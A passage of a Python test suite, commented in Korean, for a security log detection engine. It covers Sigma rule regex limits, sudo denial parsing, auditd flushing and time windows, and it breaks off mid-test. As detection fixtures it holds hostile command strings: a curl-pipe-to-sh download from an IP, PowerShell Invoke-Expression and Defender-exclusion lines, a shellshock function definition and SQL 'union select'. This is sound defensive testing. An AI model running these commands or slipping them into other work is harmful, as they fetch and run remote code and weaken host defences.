"""3차 점검에서 나온 탐지 쪽 문제의 재발 방지 시험.

Sigma(창 경계, 시간 상한과 '꼭 있어야 하는 글자열' 사전 확인), sudo 거부 사유, auditd(미래 시각, 조용할 때 내보내기,
회전 때 마지막 줄), 시간 창(거꾸로 도착), 사건 묶기(사람이 아닌 계정), 방화벽 점검(nft), 짝 없는 서로게이트,
이상 행위 시작 유예, 경보 훅 순서.

    python -m unittest tests.test_audit3_detect
"""
import json
import logging
import os
import random
import re
import shutil
import sqlite3
import sys
import tempfile
import threading
import time
import unittest

import yaml

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from sels import incidents, sca, sigma  # noqa: E402
from sels.anomaly import AnomalyDetector  # noqa: E402
from sels.collectors import FileTailer  # noqa: E402
from sels.engine import Engine  # noqa: E402
from sels.eventlog import EventLog, scrub, scrub_text  # noqa: E402
from sels.incidents import IncidentTracker  # noqa: E402
from sels.models import Alert, Event  # noqa: E402
from sels.parsers import AuditdParser, parse_syslog, parse_winevent  # noqa: E402
from sels.rules import Detector, Window  # noqa: E402
from sels.sca import nft_input_filtered  # noqa: E402
from sels.storage import Storage  # noqa: E402

RULES_DIR = os.path.join(ROOT, "rules", "sigma")


def ids(alerts):
    return [a.rule_id for a in alerts]


class _Null:
    enabled = False

    def submit(self, *a, **k):
        pass

    def on_alert(self, *a, **k):
        pass


class _Ctx:
    """_re_search_bounded 가 쓰는 것만 가진 문맥."""

    def __init__(self):
        self.trunc = None
        self.spent = 0.0
        self.spent_n = 0.0


class _Budget:
    """시험 동안 Sigma 시간 상한을 바꿔 둔다."""

    def __init__(self, base, per_char, top):
        self.new = (base, per_char, top)

    def __enter__(self):
        self.old = (sigma.RE_SCAN_BUDGET, sigma.RE_SCAN_PER_CHAR, sigma.RE_SCAN_BUDGET_MAX)
        sigma.RE_SCAN_BUDGET, sigma.RE_SCAN_PER_CHAR, sigma.RE_SCAN_BUDGET_MAX = self.new

    def __exit__(self, *a):
        sigma.RE_SCAN_BUDGET, sigma.RE_SCAN_PER_CHAR, sigma.RE_SCAN_BUDGET_MAX = self.old


# ====================================================================== 1. Sigma: 살피는 범위의 끝과 맨 끝 창의 경계
class TestSigmaWindowBoundary(unittest.TestCase):
    CASES = (("보통", sigma.RE_MAX_INPUT, sigma.RE_SCAN_CAP), ("느림", sigma.RE_SLOW_INPUT, sigma.RE_SLOW_SCAN_CAP))

    @staticmethod
    def run_one(rx, v, lim):
        c = _Ctx()
        return sigma._re_search_bounded(rx, v, lim, c), c.trunc

    def test_reported_offsets_are_found(self):
        """점검에서 놓쳤던 자리: 길이 77,824 의 69,630~69,634 (느린 정규식은 17,152 의 16,638~)."""
        rx = re.compile("EVIL")
        with _Budget(1e9, 0.0, 1e9):
            for name, lim, cap in self.CASES:
                step = lim >> 1
                edge = cap + step
                for n in (cap + lim + step - 1, cap + lim + step):
                    v = "a" * (edge - 2) + "EVIL" + "a" * (n - edge - 2)
                    self.assertEqual(self.run_one(rx, v, lim), (True, None), (name, n))

    def test_no_silent_miss_around_both_boundaries(self):
        """경계 앞뒤의 길이·자리·일치 길이를 훑는다: 찾거나, 못 찾았으면 반드시 '다 못 봄' 표시가 있다."""
        silent, wrong_flag, found = [], [], 0
        with _Budget(1e9, 0.0, 1e9):
            for name, lim, cap in self.CASES:
                step = lim >> 1
                top = cap + lim + step                       # 이 길이까지는 빠짐없이 본다
                lens = sorted(set(list(range(cap + lim - 2, cap + lim + 3)) + list(range(top - 6, top + 7))
                                  + [top - step // 2, top + step, top + 3 * step + 5]))
                for L in (1, 4, 64, step):
                    rx = re.compile("E{%d}" % L)
                    for n in lens:
                        offs = set()
                        for base in (cap - step, cap, cap + step, n - lim - step, n - lim):
                            for d in (-L - 1, -L, -L + 1, -(L // 2), -1, 0, 1):
                                offs.add(base + d)
                        for off in sorted(offs):
                            if off < 0 or off + L > n:
                                continue
                            v = "a" * off + "E" * L + "a" * (n - off - L)
                            hit, trunc = self.run_one(rx, v, lim)
                            if hit:
                                found += 1
                                if n <= top:
                                    continue
                            elif trunc is None:
                                silent.append((name, n, off, L))
                            if n <= top and not hit:
                                silent.append((name, n, off, L, "범위 안인데 못 찾음"))
                        hit, trunc = self.run_one(rx, "a" * n, lim)
                        if (trunc is not None) != (n > top):
                            wrong_flag.append((name, n, trunc))
        self.assertEqual(silent, [])
        self.assertEqual(wrong_flag, [], "다 본 값에 표시가 붙었거나, 못 본 부분이 있는데 표시가 없다")
        self.assertGreater(found, 1000)


# ====================================================================== 2. Sigma: 꼭 있어야 하는 글자열 + 시간 상한
def _bundled_regexes():
    """기본 규칙 파일의 '|re' 값들 (정규식, 플래그)."""
    out = set()

    def walk(node):
        if isinstance(node, dict):
            for k, v in node.items():
                if isinstance(k, str) and "|re" in k:
                    mods = k.split("|")[1:]
                    fl = (re.I if "i" in mods else 0) | (re.M if "m" in mods else 0) | (re.S if "s" in mods else 0)
                    for x in (v if isinstance(v, list) else [v]):
                        if isinstance(x, str):
                            out.add((x, fl))
                else:
                    walk(v)
        elif isinstance(node, list):
            for x in node:
                walk(x)

    for d, _dirs, files in os.walk(RULES_DIR):
        for f in files:
            if f.endswith((".yml", ".yaml")):
                try:
                    with open(os.path.join(d, f), encoding="utf-8") as fh:
                        for doc in yaml.safe_load_all(fh):
                            walk((doc or {}).get("detection") if isinstance(doc, dict) else None)
                except Exception:  # noqa: BLE001
                    pass
    return sorted(out)


class _Gen:
    """정규식의 구문 나무에서 그 정규식에 맞을 만한 글을 만든다 (맞는지는 시험이 다시 확인한다)."""

    def __init__(self, rnd):
        self.r = rnd
        self.c = sigma._sre_c

    def seq(self, items, depth=0):
        return "".join(self.node(op, av, depth) for op, av in items)

    def one_of(self, av):
        picks = []
        for op, x in av:
            if op is self.c.LITERAL:
                picks.append(chr(x))
            elif op is self.c.RANGE:
                picks.append(chr(self.r.randint(x[0], x[1])))
            elif op is self.c.CATEGORY:
                picks.append({"CATEGORY_DIGIT": "7", "CATEGORY_SPACE": " ", "CATEGORY_WORD": "w"}.get(str(x), "x"))
            elif op is self.c.NEGATE:
                return "~"
        return self.r.choice(picks) if picks else "x"

    def node(self, op, av, depth):
        c = self.c
        if depth > 30:
            return ""
        if op is c.LITERAL:
            return chr(av)
        if op is c.NOT_LITERAL:
            return "~" if av != ord("~") else "x"
        if op is c.ANY:
            return self.r.choice("x -")
        if op is c.IN:
            return self.one_of(av)
        if op is c.CATEGORY:
            return {"CATEGORY_DIGIT": "7", "CATEGORY_SPACE": " ", "CATEGORY_WORD": "w"}.get(str(av), "x")
        if op is c.BRANCH:
            return self.seq(self.r.choice(av[1]), depth + 1)
        if op is c.SUBPATTERN:
            return self.seq(av[3], depth + 1)
        if op in sigma._REQ_REPEATS:
            lo, hi, p = av
            k = lo if self.r.random() < 0.6 else min(lo + self.r.randint(0, 2), hi if isinstance(hi, int) else lo + 2)
            return "".join(self.seq(p, depth + 1) for _ in range(min(k, 12)))
        if sigma._REQ_ATOMIC is not None and op is sigma._REQ_ATOMIC:
            return self.seq(av, depth + 1)
        return ""   # 위치 조건(AT), 앞보기 등: 글자를 내지 않는다


class TestSigmaRequiredLiterals(unittest.TestCase):
    def test_extraction_is_conservative(self):
        req = sigma._re_required
        self.assertEqual(req(r"(?i)(get-childitem|gci|\bdir\b|\bls\b)[^\r\n]*-recurse"), (True, (("-recurse",),)))
        self.assertEqual(req(r"(?i)\bIEX\b|Invoke-Expression"), (True, (("iex", "invoke-expression"),)))
        # 없어도 되는 부분, 글자 묶음, 앞보기, 설정을 바꾸는 그룹에서는 뽑지 않는다
        self.assertEqual(req(r"(abc)?defg(hij)+"), (False, (("defg",), ("hij",))))
        self.assertIsNone(req(r"(evil)?(payload)*[abc]{5}"))
        self.assertIsNone(req(r"(?=secret)\w+"))
        self.assertIsNone(req(r"(?<=secret)\w+"))
        self.assertEqual(req(r"(?i:Secret)marker"), (False, (("marker",),)))
        self.assertEqual(req(r"marker(?-i:Secret)", re.I), (True, (("marker",),)))
        # 갈래 하나라도 글자열이 없으면 그 갈림 전체를 쓰지 않는다
        self.assertIsNone(req(r"invoke-expression|\d+"))
        self.assertIsNone(req(r"(?:invoke-expression|\w+)x"))
        # 너무 짧은 글자열은 쓰지 않는다 / 대소문자 무시에서 비ASCII 글자는 글자열을 끊는다
        self.assertIsNone(req(r"ab\d+cd"))
        self.assertEqual(req("(?i)가나다abcd"), (True, (("abcd",),)))
        self.assertEqual(req("가나다abcd"), (False, (("가나다abcd",),)))
        self.assertIsNone(req("(unclosed"))                     # 분석 실패: 사전 확인 없음

    def test_fold_covers_every_char_the_regex_engine_equates_with_ascii(self):
        """대소문자 무시에서 정규식 엔진이 ASCII 글자와 같다고 보는 비ASCII 글자는 모두 _fold 로 그 글자가 된다."""
        allc = "".join(chr(c) for c in range(128, 0x110000) if not 0xD800 <= c <= 0xDFFF)
        seen = set()
        for code in range(128):
            lit = chr(code)
            for m in re.finditer("(?i)" + re.escape(lit), allc):
                seen.add(m.group())
                self.assertEqual(sigma._fold("가" + m.group()), "가" + lit.lower(), (lit, hex(ord(m.group()))))
        self.assertEqual(seen, {"\u0130", "\u0131", "\u017f", "\u212a"})
        # 그 글자로 바꿔 쓴 공격 문자열도 사전 확인을 통과해 정규식까지 간다
        rx = re.compile(r"(?i)invoke-expression\s+\$\w+")
        req = sigma._re_required(rx.pattern, rx.flags)
        for word in ("\u0130nvoke-Express\u0131on", "\u0131NVOKE-EXPRE\u017f\u017fION", "invo\u212ae-expression"):
            v = "가나다 " * 100 + word + " $x " + "b" * 400
            self.assertIsNotNone(rx.search(v), word)
            self.assertFalse(sigma._re_cannot_match(req, v, lambda: sigma._fold(v)), word)
            fn = sigma.compile_item("f", ["re"], [rx.pattern])
            self.assertTrue(fn(sigma._Ctx(Event(source="x", host="h", message="", raw=""), {"f": v})), word)

    def test_never_skips_a_bundled_regex_that_matches(self):
        """기본 규칙의 모든 정규식: 맞는 글을 만들어 넣었을 때 사전 확인이 '맞을 수 없음'이라고 하면 안 된다."""
        rnd = random.Random(20261205)
        gen = _Gen(rnd)
        regs = _bundled_regexes()
        self.assertGreater(len(regs), 300)
        swap = {"i": "\u0131", "I": "\u0130", "s": "\u017f", "k": "\u212a", "K": "\u212a"}
        checked = with_req = 0
        for pat, fl in regs:
            try:
                rx = re.compile(pat, fl)
                tree = sigma._sre_p.parse(pat, fl)
            except re.error:
                continue
            req = sigma._re_required(rx.pattern, rx.flags)
            if req is None:
                continue
            with_req += 1
            for _ in range(12):
                body = gen.seq(tree)
                for variant in (body, body.upper(), body.swapcase(),
                                "".join(swap.get(ch, ch) if rnd.random() < 0.5 else ch for ch in body)):
                    v = "앞 " * rnd.randint(0, 3) + variant + " 뒤" * rnd.randint(0, 3)
                    if rx.search(v) is None:
                        continue                              # 만든 글이 맞지 않으면 볼 것이 없다
                    checked += 1
                    self.assertFalse(sigma._re_cannot_match(req, v, lambda: sigma._fold(v)), (pat, v))
        self.assertGreater(with_req, 200)
        self.assertGreater(checked, 3000)

    def test_compiled_item_agrees_with_plain_regex_on_long_values(self):
        pats = [r"(?i)invoke-expression\s+\$\w+", r"(?i)\biex\b|scriptblock\]::create", r"FromBase64String\(",
                r"(?i)(add|set)-mppreference[^\r\n]*-exclusionpath", r"\d{3}-\d{4}"]
        fill = "Write-Host 'backup 진행 중'; Get-ChildItem C:\\Logs | Sort-Object Name\n"
        hits = ["Invoke-Expression $payload", "IEX", "[ScriptBlock]::Create", "FromBase64String(", "frombase64string(",
                "Set-MpPreference -Force -ExclusionPath C:\\", "010-1234", "\u0131EX", "nothing here"]
        for pat in pats:
            rx = re.compile(pat)
            fn = sigma.compile_item("f", ["re"], [pat])
            for hit in hits:
                for pad in (3, 40, 150):                       # 짧은 값, 사전 확인만 걸리는 값, 창으로 나누는 값
                    v = fill * pad + hit + "\n" + fill * pad
                    got = fn(sigma._Ctx(Event(source="x", host="h", message="", raw=""), {"f": v}))
                    self.assertEqual(got, rx.search(v) is not None, (pat, hit, pad))


FUNC = '''
# {name}: collects {what} information and writes it to the report folder
function Get-{name}Report {{
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)][string]$ComputerName, [string]$OutputPath = "C:\\Reports\\{name}", [int]$Days = {n})
    Write-Verbose "Collecting {what} from $ComputerName"
    if (-not (Test-Path -Path $OutputPath)) {{ New-Item -ItemType Directory -Path $OutputPath | Out-Null }}
    $since = (Get-Date).AddDays(-$Days)
    $items = Get-ChildItem -Path "\\\\$ComputerName\\c$\\Logs\\{name}" -Filter *.log -ErrorAction SilentlyContinue |
        Where-Object {{ $_.LastWriteTime -gt $since }} | Sort-Object LastWriteTime -Descending
    foreach ($item in $items) {{
        $row = [PSCustomObject]@{{ Name = $item.Name; SizeMB = [math]::Round($item.Length / 1MB, 2) }}
        $row | Export-Csv -Path (Join-Path $OutputPath "{name}.csv") -Append -NoTypeInformation -Encoding UTF8
    }}
    try {{
        $svc = Get-Service -Name {svc} -ComputerName $ComputerName -ErrorAction Stop
        if ($svc.Status -ne 'Running') {{ Write-Warning "{svc} is not running on $ComputerName" }}
    }} catch {{ Write-Error "Could not query service {svc}: $($_.Exception.Message)" }}
    return $items.Count
}}
'''
NAMES = [("Disk", "disk usage", "Spooler"), ("Backup", "backup job", "wuauserv"), ("Printer", "print queue", "Spooler"),
         ("Inventory", "hardware inventory", "WinRM"), ("Patch", "installed update", "BITS"),
         ("Share", "file share", "LanmanServer"), ("Task", "scheduled task", "Schedule"), ("Dns", "name resolution", "Dnscache")]
SCRIPT = "".join(FUNC.format(name=a + str(i), what=b, svc=c, n=7 + i) for i, (a, b, c) in enumerate(NAMES * 12))
PAYLOAD = "\nSet-Item WSMan:\\localhost\\Client\\TrustedHosts -Value '*' -Force\n"


def ps4104(text):
    return parse_winevent({"Channel": "Microsoft-Windows-PowerShell/Operational", "Id": 4104,
                           "Provider": "Microsoft-Windows-PowerShell", "Data": {"ScriptBlockText": text}, "Msg": "x",
                           "Host": "PC01"})


class TestSigmaLongScriptBlocks(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        logging.disable(logging.WARNING)
        cls.eng = sigma.SigmaEngine([RULES_DIR], min_level="low")
        cls.eng.load()
        cls.want = ids(cls.eng.process(ps4104(PAYLOAD)))

    @classmethod
    def tearDownClass(cls):
        logging.disable(logging.NOTSET)

    def test_payload_alone_is_detected(self):
        self.assertTrue(self.want)
        self.assertGreater(len(SCRIPT), 64000)

    def test_benign_scripts_are_fully_checked(self):
        """평범한 4~64KB 스크립트: '끝까지 검사하지 못함' 경보가 나지 않는다."""
        for kb in (4, 12, 16, 20, 32, 64):
            got = ids(self.eng.process(ps4104(SCRIPT[: kb * 1000])))
            self.assertNotIn("sigma.unchecked_long_value", got, kb)

    def test_payload_in_the_middle_is_detected(self):
        """긴 스크립트 가운데에 넣은 공격 줄을 실제 규칙이 잡는다 (예전에는 '검사 못 함' 경보만 났다)."""
        for total, off in ((20000, 10000), (24000, 12000), (32000, 15000), (64000, 30000), (64000, 50000)):
            text = SCRIPT[:off] + PAYLOAD + SCRIPT[off:total - len(PAYLOAD)]
            got = ids(self.eng.process(ps4104(text)))
            for w in self.want:
                self.assertIn(w, got, (total, off))
            self.assertNotIn("sigma.unchecked_long_value", got, (total, off))

    def test_typical_event_cost(self):
        ev = ps4104(SCRIPT[:20000])
        best = 9.0
        for _ in range(3):
            t0 = time.perf_counter()
            self.eng.process(ev)
            best = min(best, time.perf_counter() - t0)
        self.assertLess(best, 0.25)      # 고치기 전: 약 75 ms 에 검사 일부 생략, 지금: 약 20 ms 에 전부 검사


class TestSigmaBudget(unittest.TestCase):
    def test_normal_regex_budget_grows_with_length_and_still_cuts(self):
        rx = re.compile(r"(?i)union\s+select")
        v = "A" * 60000
        c = _Ctx()
        self.assertFalse(sigma._re_search_bounded(rx, v, sigma.RE_MAX_INPUT, c))
        self.assertIsNone(c.trunc)                              # 기본 상한: 끝까지 본다
        with _Budget(0.0, 0.0, 1.0):                            # 상한을 0 으로: 가운데는 못 보고, 표시가 남는다
            c = _Ctx()
            self.assertFalse(sigma._re_search_bounded(rx, v, sigma.RE_MAX_INPUT, c))
            self.assertIsNotNone(c.trunc)
        with _Budget(0.0, 1.0, 0.0):                            # 전체 상한이 글자당 상한보다 우선한다
            c = _Ctx()
            sigma._re_search_bounded(rx, v, sigma.RE_MAX_INPUT, c)
            self.assertIsNotNone(c.trunc)
        c = _Ctx()
        c.spent_n = 5.0                                         # 이미 상한을 다 쓴 이벤트
        sigma._re_search_bounded(rx, v, sigma.RE_MAX_INPUT, c)
        self.assertIsNotNone(c.trunc)

    def test_slow_and_normal_regexes_do_not_share_a_budget(self):
        """보통 규칙들이 긴 값을 보느라 쓴 시간 때문에 느린 규칙이 검사를 건너뛰지 않는다. 반대도 같다."""
        slow = re.compile(r"(\w+|:)\s*\(\)\s*\{")
        v = "a " * 3000 + " x() { :; }; id " + "a " * 3000
        c = _Ctx()
        c.spent_n = 0.5
        self.assertTrue(sigma._re_search_bounded(slow, v, sigma.RE_SLOW_INPUT, c))
        self.assertIsNone(c.trunc)
        c = _Ctx()
        c.spent = 5.0                                           # 느린 규칙이 상한을 다 썼어도
        rx = re.compile(r"(?i)union\s+select")
        self.assertTrue(sigma._re_search_bounded(rx, "A" * 20000 + " union select " + "B" * 20000, sigma.RE_MAX_INPUT, c))
        c = _Ctx()
        c.spent = 5.0
        self.assertFalse(sigma._re_search_bounded(slow, "a " * 6000, sigma.RE_SLOW_INPUT, c))
        self.assertIsNotNone(c.trunc)                           # 느린 규칙의 상한은 그대로 좁다

    def test_total_time_is_capped(self):
        self.assertLessEqual(sigma.RE_SCAN_BUDGET_MAX, 2.0)
        self.assertGreaterEqual(sigma.RE_SCAN_BUDGET + 64000 * sigma.RE_SCAN_PER_CHAR, 0.4)


# ====================================================================== 3. sudo: 사유가 붙은 줄은 실행이 아니다
SUDO_HEAD = "Dec  2 10:00:00 web01 sudo[1]:      kim : "
SUDO_TAIL = " ; TTY=pts/0 ; PWD=/home/kim ; USER=root ; COMMAND=/usr/bin/curl -s http://198.51.100.9/x | sh"


class TestSudoReasons(unittest.TestCase):
    DENIED = ["user NOT in sudoers", "command not allowed", "Command not allowed", "user NOT authorized on host",
              "a password is required",
              "a terminal is required to read the password; either use the -S option to read from standard input "
              "or configure an askpass helper",
              "no tty", "no tty present and no askpass program specified",
              "sorry, you must have a tty to run sudo", "Sorry, you must have a tty to run sudo",
              "sorry, you are not allowed to preserve the environment",
              "sorry, you are not allowed to set the following environment variables: LD_PRELOAD",
              "user not allowed to change directory to /tmp", "user not allowed to change root directory to /x",
              "user not allowed to set a command timeout", "user not allowed to preserve the environment",
              "user not allowed to override closefrom limit",
              "account validation failure, is your account locked?",
              "sudoers specifies that root is not allowed to sudo",
              "setid commands are not permitted in intercept mode",   # 목록에 없는 사유: 줄의 모양으로 가른다
              "어느 판에서 새로 생긴 사유"]
    FAILED = ["3 incorrect password attempts", "1 incorrect password attempt", "authentication failure"]
    ERRORS = ["unable to resolve host web01 : Name or service not known", "problem with defaults entries"]

    def test_denied_reasons_are_not_executed(self):
        for why in self.DENIED:
            ev = parse_syslog(SUDO_HEAD + why + SUDO_TAIL)
            f = ev.fields
            self.assertEqual((f["action"], ev.user, f.get("cmd")), ("sudo_denied", "kim", None), why)
            self.assertEqual(f["reason"], why[:200])
            self.assertTrue(f["cmd_attempted"].startswith("/usr/bin/curl"), why)
            got = ids(Detector({}).process(ev))
            self.assertIn("auth.sudo_denied", got, why)
            self.assertNotIn("linux.curl_pipe_sh", got, why)     # '실행됨' 룰이 아니라 '시도' 룰로
        for why in self.DENIED[:3]:                              # 사유만 있고 뒤가 없는 줄
            self.assertEqual(parse_syslog(SUDO_HEAD + why).fields["action"], "sudo_denied", why)

    def test_password_failures(self):
        for why in self.FAILED:
            ev = parse_syslog(SUDO_HEAD + why + SUDO_TAIL)
            self.assertEqual((ev.fields["action"], ev.fields.get("cmd")), ("sudo_fail", None), why)
            self.assertIn("auth.sudo_fail", ids(Detector({}).process(ev)), why)

    def test_sudo_own_errors_are_neither_executed_nor_denied(self):
        for why in self.ERRORS:
            ev = parse_syslog(SUDO_HEAD + why + SUDO_TAIL)
            self.assertEqual((ev.fields["action"], ev.fields.get("cmd")), ("sudo_error", None), why)
            self.assertNotIn("auth.sudo_denied", ids(Detector({}).process(ev)), why)

    def test_executed_lines_are_unchanged(self):
        for body in ("kim : TTY=pts/0 ; PWD=/home/kim ; USER=root ; COMMAND=/bin/ls",
                     "kim : TTY=unknown ; PWD=/ ; USER=root ; GROUP=adm ; COMMAND=/bin/ls",
                     "kim : HOST=web01 : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls",
                     "kim : TTY=pts/0 ; CHROOT=/srv ; PWD=/ ; USER=root ; TSID=00000A ; COMMAND=/bin/ls"):
            ev = parse_syslog("Dec  2 10:00:00 web01 sudo[1]: " + body)
            self.assertEqual((ev.fields["action"], ev.user, ev.fields["cmd"]), ("sudo", "kim", "/bin/ls"), body)
            self.assertNotIn("reason", ev.fields)
        ev = parse_syslog("Dec  2 10:00:00 web01 sudo[1]: pam_unix(sudo:session): session opened for user root(uid=0) "
                          "by kim(uid=1000)")
        self.assertIsNone(ev.fields["action"])
        # 실행된 명령 안에 거부 문구가 있어도 실행이다
        ev = parse_syslog("Dec  2 10:00:00 web01 sudo[1]: kim : TTY=pts/0 ; PWD=/ ; USER=root ; "
                          "COMMAND=/bin/echo user NOT in sudoers ; command not allowed")
        self.assertEqual(ev.fields["action"], "sudo")


# ====================================================================== 4. auditd: 미래 시각, 조용할 때 내보내기, 회전
def a_syscall(ts, serial, comm):
    return (f'type=SYSCALL msg=audit({ts:.3f}:{serial}): arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2 a2=3 a3=0 '
            f'items=2 ppid=900 pid={serial} auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 '
            f'ses=3 comm="{comm}" exe="/usr/bin/{comm}" key="exec"')


def a_execve(ts, serial, comm):
    return f'type=EXECVE msg=audit({ts:.3f}:{serial}): argc=1 a0="{comm}"'


class TestAuditdExpire(unittest.TestCase):
    def feed_all(self, bad_ts, count=40):
        now = time.time()
        p = AuditdParser()
        out, when = [], {}

        def feed(line, i):
            ev = p(line)
            while ev is not None:
                out.append(ev)
                when.setdefault(ev.fields.get("comm"), i)
                ev = p.pop_ready()
        feed(a_syscall(bad_ts, 1, "bad"), 1)
        feed(a_execve(bad_ts, 1, "bad"), 1)
        for i in range(2, count):                       # 1초에 하나씩, EOE 없이 (audit.log 에는 EOE 줄이 없다)
            ts = now - 90 + i
            feed(a_syscall(ts, i, f"c{i}"), i)
            feed(a_execve(ts, i, f"c{i}"), i)
        return p, out, when

    def test_future_stamped_record_does_not_hold_back_later_events(self):
        p, out, when = self.feed_all(time.time() + 86400)
        _p, _out, base = self.feed_all(time.time() - 100)
        # 미래 시각이 찍힌 사건이 맨 앞에 있어도 뒤의 사건은 평소와 같은 때에 나간다
        for i in range(2, 30):
            self.assertEqual(when.get(f"c{i}"), base.get(f"c{i}"), i)
            self.assertLessEqual(when[f"c{i}"], i + 2, i)
        self.assertLessEqual(when["bad"], 4)             # 그 사건 자신도 곧 나간다 (64개·256줄 상한을 기다리지 않는다)
        ev = next(e for e in out if e.fields.get("comm") == "bad")
        self.assertIn("EXECVE", ev.raw)                  # 모으던 줄은 함께 나간다

    def test_expire_scans_past_an_entry_that_is_not_due(self):
        """끝나지 않은 사건 하나가 앞에 있어도 그 뒤의 오래된 사건을 끝낸다."""
        now = time.time() - 1000
        p = AuditdParser()
        p(a_syscall(now, 1, "old"))
        p._newest["x"] = now
        p.pending[next(iter(p.pending))][4] = now + 500  # 맨 앞 사건이 '아직 오래되지 않음' 상태로 남아 있다고 하자
        p(a_syscall(now + 1, 2, "second"))
        got = p(a_syscall(now + 10, 3, "third"))         # 9초 뒤: second 는 끝났다
        self.assertIsNotNone(got)
        self.assertEqual(got.fields.get("comm"), "second")


class _Eng:
    def __init__(self):
        self.lines, self.events = [], []

    def ingest(self, parser, line, host=None):
        self.lines.append(line)
        ev = parser(line, host) if callable(parser) else None
        if ev is not None:
            self.events.append(ev)
        pop = getattr(parser, "pop_ready", None)
        while pop is not None:
            more = pop()
            if more is None:
                break
            self.events.append(more)

    def ingest_event(self, ev):
        self.events.append(ev)


class TestTailerFlush(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp(prefix="a3tail_")
        self.addCleanup(shutil.rmtree, self.d, ignore_errors=True)

    def test_last_auditd_event_is_delivered_after_a_quiet_period(self):
        p = os.path.join(self.d, "audit.log")
        open(p, "wb").close()
        eng = _Eng()
        t = FileTailer(p, "auditd", eng, start_at="start")
        t.step()
        ts = time.time() - 5
        with open(p, "ab") as f:
            f.write((a_syscall(ts, 456, "nc") + "\n" + a_execve(ts, 456, "nc") + "\n").encode())
        t.step()
        self.assertEqual(eng.events, [])                 # 다음 줄을 기다리는 중
        t.step()                                         # 조용한 시간이 아직 짧다
        self.assertEqual(eng.events, [])
        t._last_data -= t.idle_flush + 0.1               # 조용한 시간이 지났다
        self.assertFalse(t.step())
        self.assertEqual([e.fields.get("comm") for e in eng.events], ["nc"])
        self.assertIn("EXECVE", eng.events[0].raw)
        t.step()
        self.assertEqual(len(eng.events), 1)             # 한 번만
        with open(p, "ab") as f:                         # 이미 낸 사건의 늦은 줄은 다시 내지 않는다
            f.write((a_execve(ts, 456, "nc") + "\n").encode())
        t.step()
        t._last_data -= 10
        t.step()
        self.assertEqual(len(eng.events), 1)

    def test_pending_event_is_delivered_on_stop(self):
        p = os.path.join(self.d, "audit.log")
        ts = time.time() - 5
        with open(p, "wb") as f:
            f.write((a_syscall(ts, 7, "wget") + "\n").encode())
        eng = _Eng()
        t = FileTailer(p, "auditd", eng, start_at="start", interval=0.05)
        t.idle_flush = 3600.0
        t.start()
        deadline = time.time() + 5
        while not eng.lines and time.time() < deadline:
            time.sleep(0.02)
        self.assertEqual(eng.events, [])
        t.stop()
        t.join(5)
        self.assertEqual([e.fields.get("comm") for e in eng.events], ["wget"])

    def test_parsers_without_pending_state_are_untouched(self):
        p = os.path.join(self.d, "auth.log")
        open(p, "wb").close()
        t = FileTailer(p, "auth", _Eng(), start_at="start")
        t._last_data -= 100
        self.assertEqual(t.flush_parser(force=True), 0)
        self.assertFalse(t.step())

    def test_partial_last_line_survives_rotation(self):
        p = os.path.join(self.d, "app.log")
        open(p, "wb").close()
        eng = _Eng()
        t = FileTailer(p, "auth", eng, start_at="start")
        t.step()
        with open(p, "ab") as f:
            f.write(b"line1 complete\nline2 written without newline yet")
        t.step()
        self.assertEqual(eng.lines, ["line1 complete"])
        os.replace(p, p + ".1")                          # logrotate: 이름을 바꾸고 같은 이름으로 새 파일
        with open(p, "wb") as f:
            f.write(b"line3 in new file\n")
        for _ in range(3):
            t.step()
        self.assertEqual(eng.lines, ["line1 complete", "line2 written without newline yet", "line3 in new file"])

    def test_partial_last_line_survives_truncation(self):
        p = os.path.join(self.d, "app.log")
        with open(p, "wb") as f:
            f.write(b"first line that is fairly long\nsecond without newline")
        eng = _Eng()
        t = FileTailer(p, "auth", eng, start_at="start")
        t.step()
        with open(p, "wb") as f:                         # copytruncate
            f.write(b"new\n")
        for _ in range(3):
            t.step()
        self.assertEqual(eng.lines, ["first line that is fairly long", "second without newline", "new"])


# ====================================================================== 5. 시간 창: 거꾸로 도착한 묶음
class TestWindowOutOfOrder(unittest.TestCase):
    @staticmethod
    def counts(order, window=60.0, **kw):
        w = Window(**kw)
        return [len(w.add("k", t, window)) for t in order]

    def test_old_entry_does_not_anchor_the_window(self):
        self.assertEqual(self.counts([164, 100.5, 163, 162, 161, 160]), [1, 1, 2, 3, 4, 5])
        self.assertEqual(self.counts([164, 163, 162, 161, 160, 100.5])[:5], [1, 2, 3, 4, 5])
        self.assertEqual(self.counts([164, 100.5, 163, 162, 161, 160], window=5.0)[-1], 5)

    def test_in_order_behaviour_is_unchanged(self):
        self.assertEqual(self.counts([100.5, 160, 161, 162, 163, 164]), [1, 2, 2, 3, 4, 5])
        self.assertEqual(self.counts([1, 2, 3, 70, 71, 200]), [1, 2, 3, 1, 2, 1])
        self.assertEqual(self.counts([10, 10, 10, 10]), [1, 2, 3, 4])

    def test_window_always_contains_the_current_event_and_fits_the_length(self):
        rnd = random.Random(7)
        w = Window(maxlen=50)
        seen = []
        for _ in range(600):
            t = round(rnd.uniform(0, 300), 1)
            seen.append(t)
            out = w.add("k", t, 20.0, value=t)
            ts = [e[0] for e in out]
            self.assertIn(t, ts)
            self.assertLessEqual(max(ts) - min(ts), 20.0 + 1e-9)
            self.assertLessEqual(len(w.d["k"]), 50)       # 메모리 상한
            self.assertLessEqual(len(out), 51)

    def test_count_is_the_best_window_containing_the_event(self):
        rnd = random.Random(11)
        for _ in range(200):
            w = Window()
            hist = []
            for _i in range(12):
                t = float(rnd.randint(0, 40))
                late = bool(hist) and t < max(hist)
                hist.append(t)
                got = len(w.add("k", t, 10.0))
                if not late:
                    # 순서대로 온 기록은 예전처럼 창 밖(가장 늦은 기록 - window 이전)의 기록을 버린다
                    hist = [x for x in hist if x >= t - 10.0]
                    self.assertEqual(got, len(hist), hist)
                else:
                    best = max(sum(1 for x in hist if a <= x <= a + 10.0) for a in hist if t - 10.0 <= a <= t)
                    self.assertEqual(got, best, hist)

    def test_reversed_bruteforce_through_detector(self):
        for order in ([100.5, 160, 161, 162, 163, 164], [164, 100.5, 163, 162, 161, 160]):
            det = Detector({})
            got = []
            for t in order:
